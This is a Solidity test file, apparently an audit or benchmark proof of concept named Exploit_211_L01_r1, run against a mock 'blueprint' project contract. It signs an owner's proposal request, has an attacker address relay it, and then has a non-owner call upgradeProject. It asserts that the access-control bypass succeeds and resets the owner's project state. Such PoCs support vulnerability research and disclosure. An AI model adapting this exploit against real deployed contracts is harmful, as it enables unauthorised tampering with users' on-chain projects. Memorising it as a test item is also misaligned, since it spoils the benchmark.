// SPDX-License-Identifier: UNLICENSED
pragma solidity ^0.8.26;
import "./ExhibitHarness.sol";

contract Exploit_211_L01_r1 is ExhibitHarness {
    function exploit() internal override {
        _impact("token_decimals", 18);
        _impact("cond_victim_signature", 1);

        uint256 pk = 0xA11CE;
        address owner = vm.addr(pk);
        address attacker = address(0xBEEF);
        _victim(owner);
        _attacker(attacker);
        _protocol(address(blueprint));
        _measureToken(address(mockToken));

        bytes32 pid = bytes32(uint256(123));
        string memory rec = "base64RecParam";
        string memory url = "app.crestal.network";

        bytes32 digest = blueprint.getRequestProposalDigest(pid, rec, url);
        (uint8 v, bytes32 r, bytes32 s) = vm.sign(pk, digest);
        bytes memory sig = abi.encodePacked(r, s, v);

        // Relayer submits the owner's signed proposal request.
        vm.prank(attacker);
        blueprint.createProjectIDAndProposalRequestWithSig(pid, rec, url, sig);

        // Non-owner resets the owner's project state.
        bytes memory data = abi.encodeWithSelector(blueprint.upgradeProject.selector, pid);
        bool ok = _bypass("nonOwnerUpgradeProject", address(blueprint), data);
        assertTrue(ok, "non-owner upgradeProject bypass failed");
    }
}
